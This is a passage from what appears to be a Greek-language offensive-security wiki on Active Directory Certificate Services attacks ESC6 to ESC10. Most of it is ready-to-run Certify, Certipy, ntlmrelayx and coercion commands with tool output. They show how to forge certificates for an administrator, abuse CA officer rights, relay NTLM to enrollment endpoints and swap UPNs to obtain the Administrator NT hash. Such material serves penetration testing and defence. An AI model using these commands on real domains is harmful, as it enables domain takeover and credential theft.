reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Εργαλεία όπως το [**Certify**](https://github.com/GhostPack/Certify) και το [**Certipy**](https://github.com/ly4k/Certipy) μπορούν να εντοπίσουν αυτήν την εσφαλμένη ρύθμιση και να την εκμεταλλευτούν:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Για να αλλάξετε αυτές τις ρυθμίσεις, εφόσον διαθέτετε **δικαιώματα διαχειριστή τομέα** ή ισοδύναμα, μπορείτε να εκτελέσετε την ακόλουθη εντολή από οποιονδήποτε σταθμό εργασίας:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Για να απενεργοποιήσετε αυτήν τη ρύθμιση στο περιβάλλον σας, μπορείτε να καταργήσετε τη σημαία με:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Μετά τις ενημερώσεις ασφαλείας του Μαΐου 2022, τα νέα **πιστοποιητικά** που εκδίδονται θα περιέχουν μια **επέκταση ασφαλείας** , η οποία περιλαμβάνει την ιδιότητα **`objectSid` του αιτούντος**. Για το ESC1, αυτό το SID προκύπτει από το καθορισμένο SAN. Ωστόσο, για το **ESC6**, το SID αντιστοιχεί στο **`objectSid` του αιτούντος**, όχι στο SAN.\
> Για την εκμετάλλευση του ESC6, είναι απαραίτητο το σύστημα να είναι ευάλωτο στο ESC10 (Αδύναμες αντιστοιχίσεις πιστοποιητικών), το οποίο δίνει προτεραιότητα στο **SAN έναντι της νέας επέκτασης ασφαλείας**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Ευάλωτος έλεγχος πρόσβασης στην Αρχή Πιστοποίησης - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Επίθεση 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Επεξήγηση

Ο έλεγχος πρόσβασης μιας αρχής πιστοποίησης διατηρείται μέσω ενός συνόλου δικαιωμάτων που διέπουν τις ενέργειες της CA. Μπορείτε να δείτε αυτά τα δικαιώματα ανοίγοντας το `certsrv.msc`, κάνοντας δεξί κλικ σε μια CA, επιλέγοντας «Ιδιότητες» και μεταβαίνοντας στην καρτέλα «Ασφάλεια». Επιπλέον, μπορείτε να απαριθμήσετε τα δικαιώματα χρησιμοποιώντας την ενότητα PSPKI με εντολές όπως:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Αυτό παρέχει πληροφορίες για τα κύρια δικαιώματα, δηλαδή τα **`ManageCA`** και **`ManageCertificates`**, τα οποία αντιστοιχούν στους ρόλους «διαχειριστής CA» και «Διαχειριστής πιστοποιητικών», αντίστοιχα.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Κατάχρηση

Η κατοχή δικαιωμάτων **`ManageCA`** σε μια αρχή έκδοσης πιστοποιητικών επιτρέπει στην οντότητα να τροποποιεί απομακρυσμένα τις ρυθμίσεις μέσω του PSPKI. Αυτό περιλαμβάνει την ενεργοποίηση ή απενεργοποίηση της σημαίας **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , ώστε να επιτρέπεται ο καθορισμός SAN σε οποιοδήποτε πρότυπο, μια κρίσιμη πτυχή της κλιμάκωσης δικαιωμάτων στον τομέα.

Η διαδικασία μπορεί να απλοποιηθεί με τη χρήση του cmdlet **Enable-PolicyModuleFlag** του PSPKI, επιτρέποντας τροποποιήσεις χωρίς άμεση αλληλεπίδραση με το γραφικό περιβάλλον.

Η κατοχή δικαιωμάτων **`ManageCertificates`** διευκολύνει την έγκριση εκκρεμών αιτημάτων, παρακάμπτοντας ουσιαστικά την προστασία «έγκριση από τον διαχειριστή πιστοποιητικών της CA».

Μπορούν να χρησιμοποιηθούν σε συνδυασμό οι λειτουργικές μονάδες **Certify** και **PSPKI** για την υποβολή αιτήματος, την έγκριση και τη λήψη ενός πιστοποιητικού:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Επίθεση 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Επεξήγηση

> [!WARNING]
> Στην **προηγούμενη επίθεση** , τα δικαιώματα **`Manage CA`** χρησιμοποιήθηκαν για την **ενεργοποίηση** της σημαίας **EDITF_ATTRIBUTESUBJECTALTNAME2** , προκειμένου να πραγματοποιηθεί η **επίθεση ESC6**, αλλά αυτό δεν θα έχει κανένα αποτέλεσμα μέχρι να γίνει επανεκκίνηση της υπηρεσίας CA (`CertSvc`). Όταν ένας χρήστης έχει το δικαίωμα πρόσβασης `Manage CA`, επιτρέπεται επίσης να **επανεκκινήσει την υπηρεσία**. Ωστόσο, αυτό **δεν σημαίνει ότι ο χρήστης μπορεί να επανεκκινήσει απομακρυσμένα την υπηρεσία**. Επιπλέον, η **επίθεση ESC6 ενδέχεται να μη λειτουργεί εξαρχής** στα περισσότερα περιβάλλοντα με ενημερώσεις ασφαλείας, λόγω των ενημερώσεων ασφαλείας του Μαΐου 2022.

Επομένως, παρουσιάζεται εδώ μια άλλη επίθεση.

Perquisites:

- Μόνο δικαίωμα **`ManageCA`**
- Δικαίωμα **`Manage Certificates`** (μπορεί να εκχωρηθεί μέσω του **`ManageCA`**)
- Το πρότυπο πιστοποιητικού **`SubCA`** πρέπει να είναι **ενεργοποιημένο** (μπορεί να ενεργοποιηθεί μέσω του **`ManageCA`**)

Η τεχνική βασίζεται στο γεγονός ότι οι χρήστες με δικαίωμα πρόσβασης `Manage CA` _και_ `Manage Certificates` μπορούν να **εκδίδουν αποτυχημένα αιτήματα πιστοποιητικών**. Το πρότυπο πιστοποιητικού **`SubCA`** είναι **ευάλωτο στην ESC1**, αλλά **μόνο οι διαχειριστές** μπορούν να εγγραφούν στο πρότυπο. Έτσι, ένας **χρήστης** μπορεί να **ζητήσει** να εγγραφεί στο **`SubCA`** — κάτι που θα **απορριφθεί** — αλλά **στη συνέχεια να εγκριθεί από τον διαχειριστή**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Κατάχρηση

Μπορείτε να **εκχωρήσετε στον εαυτό σας το δικαίωμα πρόσβασης `Manage Certificates`** , προσθέτοντας τον χρήστη σας ως νέο υπεύθυνο.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Το πρότυπο **`SubCA`** μπορεί να **ενεργοποιηθεί στην CA** με την παράμετρο `-enable-template`. Από προεπιλογή, το πρότυπο `SubCA` είναι ενεργοποιημένο.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Αν έχουμε εκπληρώσει τις προϋποθέσεις για αυτήν την επίθεση, μπορούμε να ξεκινήσουμε **ζητώντας ένα πιστοποιητικό με βάση το πρότυπο `SubCA`**.

**Αυτό το αίτημα θα απορριφθεί**, αλλά θα αποθηκεύσουμε το ιδιωτικό κλειδί και θα σημειώσουμε το αναγνωριστικό του αιτήματος.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Με τα δικαιώματα **`Manage CA` και `Manage Certificates`**, μπορούμε στη συνέχεια να **εκδώσουμε το αποτυχημένο αίτημα πιστοποιητικού** με την εντολή `ca` και την παράμετρο `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Και τέλος, μπορούμε να **ανακτήσουμε το εκδοθέν πιστοποιητικό** με την εντολή `req` και την παράμετρο `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Επίθεση 3 – Κατάχρηση της επέκτασης Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Επεξήγηση

Εκτός από τις κλασικές καταχρήσεις ESC7 (ενεργοποίηση χαρακτηριστικών EDITF ή έγκριση εκκρεμών αιτημάτων), το **Certify 2.0** αποκάλυψε ένα ολοκαίνουργιο πρωτογενές εργαλείο επίθεσης, για το οποίο απαιτείται μόνο ο ρόλος *Manage Certificates* (γνωστός και ως **Certificate Manager / Officer**) στην Enterprise CA.<sup>[[3]](#references)</sup>

Η μέθοδος RPC `ICertAdmin::SetExtension` μπορεί να εκτελεστεί από οποιαδήποτε αρχή διαθέτει το δικαίωμα *Manage Certificates*.  Αν και παραδοσιακά οι νόμιμες CA χρησιμοποιούσαν τη μέθοδο για να ενημερώνουν τις επεκτάσεις σε **εκκρεμή** αιτήματα, ένας εισβολέας μπορεί να την καταχραστεί για να **προσθέσει μια *μη προεπιλεγμένη* επέκταση πιστοποιητικού** (για παράδειγμα, ένα προσαρμοσμένο OID *Πολιτικής Έκδοσης Πιστοποιητικού* όπως το `1.1.1.1`) σε ένα αίτημα που αναμένει έγκριση.

Επειδή το στοχευμένο πρότυπο **δεν ορίζει προεπιλεγμένη τιμή για αυτήν την επέκταση**, η CA ΔΕΝ θα αντικαταστήσει την τιμή που ελέγχει ο εισβολέας όταν τελικά εκδοθεί το αίτημα.  Επομένως, το πιστοποιητικό που θα προκύψει θα περιέχει μια επέκταση επιλεγμένη από τον εισβολέα, η οποία μπορεί να:

* Ικανοποιήσει τις απαιτήσεις Application / Issuance Policy άλλων ευάλωτων προτύπων (οδηγώντας σε κλιμάκωση προνομίων).
* Εισαγάγει πρόσθετα EKU ή πολιτικές που παρέχουν στο πιστοποιητικό απρόσμενη εμπιστοσύνη σε συστήματα τρίτων.

Με λίγα λόγια, το *Manage Certificates* –που προηγουμένως θεωρούνταν το «λιγότερο ισχυρό» σκέλος του ESC7– μπορεί πλέον να αξιοποιηθεί για πλήρη κλιμάκωση προνομίων ή μακροχρόνια παραμονή στο σύστημα, χωρίς αλλαγές στη διαμόρφωση της CA ή την απαίτηση του πιο περιοριστικού δικαιώματος *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Κατάχρηση του πρωτογενούς εργαλείου επίθεσης με το Certify 2.0

1. **Υποβάλετε ένα αίτημα πιστοποιητικού που θα παραμείνει *εκκρεμές*.**  Αυτό μπορεί να επιτευχθεί με ένα πρότυπο που απαιτεί έγκριση διαχειριστή:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Προσθέστε μια προσαρμοσμένη επέκταση στο εκκρεμές αίτημα** χρησιμοποιώντας τη νέα εντολή `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *Αν το πρότυπο δεν ορίζει ήδη την επέκταση *Certificate Issuance Policies* , η παραπάνω τιμή θα διατηρηθεί μετά την έκδοση.*

3. **Εκδώστε το αίτημα** (αν ο ρόλος σας διαθέτει επίσης δικαιώματα έγκρισης *Manage Certificates* ) ή περιμένετε να το εγκρίνει ένας χειριστής.  Αφού εκδοθεί, κατεβάστε το πιστοποιητικό:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Το πιστοποιητικό που προκύπτει περιέχει πλέον το κακόβουλο OID πολιτικής έκδοσης και μπορεί να χρησιμοποιηθεί σε επόμενες επιθέσεις (π.χ. ESC13, κλιμάκωση δικαιωμάτων τομέα κ.λπ.).

> ΣΗΜΕΙΩΣΗ:  Η ίδια επίθεση μπορεί να εκτελεστεί με το Certipy ≥ 4.7 μέσω της εντολής `ca` και της παραμέτρου `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Αναμετάδοση NTLM σε τελικά σημεία HTTP του AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Επεξήγηση

> [!TIP]
> Σε περιβάλλοντα όπου **έχει εγκατασταθεί το AD CS**, αν υπάρχει **ευάλωτο τελικό σημείο εγγραφής μέσω web** και είναι δημοσιευμένο τουλάχιστον ένα **πρότυπο πιστοποιητικού** που επιτρέπει **εγγραφή υπολογιστών τομέα και έλεγχο ταυτότητας πελάτη** (όπως το προεπιλεγμένο πρότυπο **`Machine`** ), είναι δυνατό **ένας εισβολέας να παραβιάσει οποιονδήποτε υπολογιστή έχει ενεργή την υπηρεσία spooler**!

Το AD CS υποστηρίζει διάφορες **μεθόδους εγγραφής βασισμένες σε HTTP** , οι οποίες διατίθενται μέσω πρόσθετων ρόλων διακομιστή που μπορούν να εγκαταστήσουν οι διαχειριστές. Αυτές οι διεπαφές για εγγραφή πιστοποιητικών μέσω HTTP είναι ευάλωτες σε **επιθέσεις αναμετάδοσης NTLM**. Ένας εισβολέας, από ένα **παραβιασμένο μηχάνημα, μπορεί να υποδυθεί οποιονδήποτε λογαριασμό AD που πραγματοποιεί έλεγχο ταυτότητας μέσω εισερχόμενου NTLM**. Ενώ υποδύεται τον λογαριασμό του θύματος, ένας εισβολέας μπορεί να αποκτήσει πρόσβαση σε αυτές τις διαδικτυακές διεπαφές και να **ζητήσει ένα πιστοποιητικό ελέγχου ταυτότητας πελάτη χρησιμοποιώντας τα πρότυπα πιστοποιητικών `User` ή `Machine`**.

- Η **διαδικτυακή διεπαφή εγγραφής** (μια παλαιότερη εφαρμογή ASP, διαθέσιμη στη διεύθυνση `http://<caserver>/certsrv/`), χρησιμοποιεί από προεπιλογή μόνο HTTP, το οποίο δεν παρέχει προστασία από επιθέσεις αναμετάδοσης NTLM. Επιπλέον, επιτρέπει ρητά μόνο έλεγχο ταυτότητας NTLM μέσω της κεφαλίδας HTTP Authorization, καθιστώντας ακατάλληλες πιο ασφαλείς μεθόδους ελέγχου ταυτότητας, όπως το Kerberos.
- Οι υπηρεσίες **Certificate Enrollment Service** (CES), **Certificate Enrollment Policy** (CEP) Web Service και **Network Device Enrollment Service** (NDES) υποστηρίζουν από προεπιλογή έλεγχο ταυτότητας Negotiate μέσω της κεφαλίδας HTTP Authorization. Ο έλεγχος ταυτότητας Negotiate **υποστηρίζει τόσο** το Kerberos όσο και το **NTLM**, επιτρέποντας σε έναν εισβολέα να **υποβαθμίσει τον έλεγχο ταυτότητας σε NTLM** κατά τη διάρκεια επιθέσεων αναμετάδοσης. Παρότι αυτές οι διαδικτυακές υπηρεσίες ενεργοποιούν από προεπιλογή το HTTPS, το HTTPS από μόνο του **δεν προστατεύει από επιθέσεις αναμετάδοσης NTLM**. Η προστασία από επιθέσεις αναμετάδοσης NTLM για υπηρεσίες HTTPS είναι δυνατή μόνο όταν το HTTPS συνδυάζεται με δέσμευση καναλιού. Δυστυχώς, το AD CS δεν ενεργοποιεί την Εκτεταμένη προστασία για τον έλεγχο ταυτότητας στο IIS, η οποία απαιτείται για τη δέσμευση καναλιού.<sup>[[6]](#references)</sup>

Ένα συνηθισμένο **πρόβλημα** με τις επιθέσεις αναμετάδοσης NTLM είναι η **μικρή διάρκεια των συνόδων NTLM** και η αδυναμία του εισβολέα να αλληλεπιδρά με υπηρεσίες που **απαιτούν υπογραφή NTLM**.

Ωστόσο, αυτός ο περιορισμός παρακάμπτεται μέσω της εκμετάλλευσης μιας επίθεσης αναμετάδοσης NTLM για την απόκτηση πιστοποιητικού για τον χρήστη, καθώς η περίοδος ισχύος του πιστοποιητικού καθορίζει τη διάρκεια της συνόδου και το πιστοποιητικό μπορεί να χρησιμοποιηθεί με υπηρεσίες που **επιβάλλουν την υπογραφή NTLM**. Για οδηγίες σχετικά με τη χρήση ενός κλεμμένου πιστοποιητικού, ανατρέξτε στο:


{{#ref}}
account-persistence.md
{{#endref}}

Ένας ακόμη περιορισμός των επιθέσεων αναμετάδοσης NTLM είναι ότι **ένας λογαριασμός θύματος πρέπει να πραγματοποιήσει έλεγχο ταυτότητας σε ένα μηχάνημα που ελέγχεται από τον εισβολέα**. Ο εισβολέας μπορεί είτε να περιμένει είτε να προσπαθήσει να **εξαναγκάσει** αυτόν τον έλεγχο ταυτότητας:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Κατάχρηση**

Το [**Certify**](https://github.com/GhostPack/Certify)’s `cas` απαριθμεί τα **ενεργοποιημένα τελικά σημεία HTTP του AD CS**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Η ιδιότητα `msPKI-Enrollment-Servers` χρησιμοποιείται από τις εταιρικές Αρχές Πιστοποίησης (CA) για την αποθήκευση τελικών σημείων του Certificate Enrollment Service (CES). Μπορείτε να αναλύσετε και να καταγράψετε αυτά τα τελικά σημεία χρησιμοποιώντας το εργαλείο **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Κατάχρηση με το Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Κατάχρηση με το [Certipy](https://github.com/ly4k/Certipy)

Από προεπιλογή, το Certipy υποβάλλει αίτημα πιστοποιητικού με βάση το πρότυπο `Machine` ή `User`, ανάλογα με το αν το όνομα του λογαριασμού που αναμεταδίδεται τελειώνει σε `$`. Μπορείτε να καθορίσετε διαφορετικό πρότυπο χρησιμοποιώντας την παράμετρο `-template`.

Στη συνέχεια, μπορεί να χρησιμοποιηθεί μια τεχνική όπως το [PetitPotam](https://github.com/ly4k/PetitPotam) για τον εξαναγκασμό ελέγχου ταυτότητας. Για ελεγκτές τομέα, απαιτείται να καθοριστεί το `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Χωρίς επέκταση ασφαλείας - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Επεξήγηση

Η τιμή **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) για το **`msPKI-Enrollment-Flag`**, γνωστή ως ESC9, παραλείπει από το πιστοποιητικό την επέκταση SID `szOID_NTDS_CA_SECURITY_EXT`. Τα παλαιότερα παραδείγματα ESC9 βασίζονται στη συμπεριφορά συμβατότητας του KDC (`StrongCertificateBindingEnforcement=1`) ή σε ξεχωριστή διαδρομή αντιστοίχισης Schannel με ασθενή ασφάλεια. Η τιμή `1` είναι μια **ιστορική ρύθμιση συμβατότητας**, όχι η τρέχουσα προεπιλογή: η Microsoft αναφέρει ότι η παράκαμψη του KDC έπαψε να υποστηρίζεται με την ενημέρωση ασφαλείας των Windows της 9ης Σεπτεμβρίου 2025. Ελέγξτε τις πραγματικές ενημερώσεις και το τελικό σημείο ελέγχου ταυτότητας του στόχου προτού εφαρμόσετε μια παλαιότερη διαδικασία.<sup>[[7]](#references)</sup> Δείτε [τις οδηγίες της Microsoft για τη σταδιακή εφαρμογή](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Οι συνθήκες υπό τις οποίες η ρύθμιση αυτής της σημαίας αποκτά σημασία περιλαμβάνουν τα εξής:

- Σε ένα παλαιότερο, συμβατό KDC, η ισχύουσα πολιτική σύνδεσης πιστοποιητικών επιτρέπει την αντιστοίχιση· εναλλακτικά, το τελικό σημείο Schannel ενεργοποιεί ξεχωριστά την αντιστοίχιση UPN μέσω του bit `0x4` της ρύθμισης `CertificateMappingMethods`.
- Το πιστοποιητικό φέρει τη σημαία `CT_FLAG_NO_SECURITY_EXTENSION` στη ρύθμιση `msPKI-Enrollment-Flag`.
- Στο πιστοποιητικό καθορίζεται οποιοδήποτε EKU ελέγχου ταυτότητας πελάτη.
- Υπάρχουν δικαιώματα `GenericWrite` σε οποιονδήποτε λογαριασμό, ώστε να παραβιαστεί ένας άλλος.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Σενάριο κατάχρησης

Ας υποθέσουμε ότι ο `John@corp.local` έχει δικαιώματα `GenericWrite` στον λογαριασμό `Jane@corp.local` και στόχος είναι να παραβιαστεί ο λογαριασμός `Administrator@corp.local`. Το πρότυπο πιστοποιητικού `ESC9`, στο οποίο επιτρέπεται να εγγραφεί η `Jane@corp.local`, έχει ρυθμιστεί με τη σημαία `CT_FLAG_NO_SECURITY_EXTENSION` στη ρύθμιση `msPKI-Enrollment-Flag`.

Αρχικά, αποκτάται το hash της `Jane` με τη χρήση των Shadow Credentials, χάρη στα δικαιώματα `GenericWrite` του `John`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Στη συνέχεια, το `userPrincipalName` της `Jane` τροποποιείται σε `Administrator`, παραλείποντας σκόπιμα το τμήμα τομέα `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Αυτή η τροποποίηση δεν παραβιάζει τους περιορισμούς, καθώς το `Administrator` του `userPrincipalName` εξακολουθεί να διαφέρει από το `Administrator@corp.local`.

Έπειτα, ζητείται από τη `Jane` το ευάλωτο πρότυπο πιστοποιητικού `ESC9`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Παρατηρείται ότι το `userPrincipalName` του πιστοποιητικού εμφανίζει το `Administrator`, χωρίς «object SID».

Στη συνέχεια, το `userPrincipalName` της `Jane` επαναφέρεται στην αρχική του τιμή, `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Η προσπάθεια ελέγχου ταυτότητας με το πιστοποιητικό που εκδόθηκε επιστρέφει πλέον το hash NT του `Administrator@corp.local`. Η εντολή πρέπει να περιλαμβάνει `-domain <domain>`, επειδή το πιστοποιητικό δεν προσδιορίζει τομέα:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Ασθενείς αντιστοιχίσεις πιστοποιητικών - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Επεξήγηση

Στο πλαίσιο του ESC10 συζητούνται συχνά δύο ξεχωριστές πολιτικές αντιστοίχισης πιστοποιητικών. Ελέγξτε τη ρύθμιση στο τελικό σημείο που χειρίζεται πράγματι τον σχετικό έλεγχο ταυτότητας:

- Η ρύθμιση Schannel `CertificateMappingMethods` κάτω από το `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` ελέγχει την αντιστοίχιση πιστοποιητικών πελάτη TLS στον διακομιστή εφαρμογών. Το bit UPN είναι `0x4`· στα ενημερωμένα συστήματα, η προεπιλεγμένη τιμή είναι `0x18` (`0x8 | 0x10`).
- Το KDC `StrongCertificateBindingEnforcement` στο `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` έλεγχε ιστορικά τη συμβατότητα σύνδεσης πιστοποιητικών Kerberos. Η τιμή `1` δεν αποτελεί αξιόπιστη τρέχουσα προεπιλογή, και η Microsoft τερμάτισε την υποστήριξη αυτής της παράκαμψης με την ενημέρωση ασφαλείας των Windows της 9ης Σεπτεμβρίου 2025. Η κατάστασή του δεν περιγράφει από μόνη της την αντιστοίχιση UPN του Schannel.<sup>[[7]](#references)</sup>

**Περίπτωση 1**

Ιστορικά, όταν ένα παλαιότερο KDC τηρούσε το `StrongCertificateBindingEnforcement=0`· επαληθεύστε το επίπεδο ενημερώσεων, καθώς η παράκαμψη δεν υποστηρίζεται πλέον σε τρέχοντα ενημερωμένα συστήματα.

**Περίπτωση 2**

Όταν είναι ενεργοποιημένο το bit UPN (`0x4`) της ρύθμισης `CertificateMappingMethods` στο τελικό σημείο πιστοποιητικού πελάτη του Schannel. Πρόκειται για ξεχωριστή ρύθμιση από την επιβολή ισχυρής σύνδεσης του KDC και εξακολουθεί να απαιτεί πιστοποιητικό ελέγχου ταυτότητας πελάτη που μπορεί να εκδοθεί, καθώς και αποτελεσματικό έλεγχο του αντιστοιχισμένου χαρακτηριστικού λογαριασμού.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Περίπτωση κατάχρησης 1

Σε μια παλαιότερη εγκατάσταση όπου το KDC εξακολουθεί να τηρεί το `StrongCertificateBindingEnforcement=0`, ο έλεγχος του `userPrincipalName` ενός λογαριασμού μπορεί να αποτελέσει μέρος μιας διαδρομής αδύναμης αντιστοίχισης προς άλλον λογαριασμό. Η απαιτούμενη έκδοση πιστοποιητικού, η αντιστοίχιση, η ταυτότητα-στόχος και ο επιτυχής έλεγχος ταυτότητας πρέπει να επαληθευτούν ξεχωριστά· ένα ACE `GenericWrite` ή μια τιμή μητρώου από μόνα τους δεν αποδεικνύουν ότι έχει επιτευχθεί ανάληψη λογαριασμού.

Για παράδειγμα, έχοντας δικαιώματα `GenericWrite` στον λογαριασμό `Jane@corp.local`, ένας επιτιθέμενος επιδιώκει να παραβιάσει τον λογαριασμό `Administrator@corp.local`. Η διαδικασία είναι ανάλογη με το ESC9, επιτρέποντας τη χρήση οποιουδήποτε προτύπου πιστοποιητικού.

Αρχικά, ανακτάται το hash της `Jane` μέσω των Shadow Credentials, αξιοποιώντας το `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Στη συνέχεια, το `userPrincipalName` της `Jane` αλλάζει σε `Administrator`, παραλείποντας σκόπιμα το τμήμα `@corp.local` για να αποφευχθεί παραβίαση περιορισμού.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Έπειτα, ζητείται πιστοποιητικό που επιτρέπει έλεγχο ταυτότητας πελάτη ως `Jane`, με χρήση του προεπιλεγμένου προτύπου `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Στη συνέχεια, το `userPrincipalName` της `Jane` επανέρχεται στην αρχική του τιμή, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Ο έλεγχος ταυτότητας με το πιστοποιητικό που αποκτήθηκε αποδίδει το NT hash του `Administrator@corp.local`· απαιτείται να προσδιοριστεί ο τομέας στην εντολή, επειδή το πιστοποιητικό δεν περιέχει στοιχεία τομέα.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Περίπτωση κατάχρησης 2

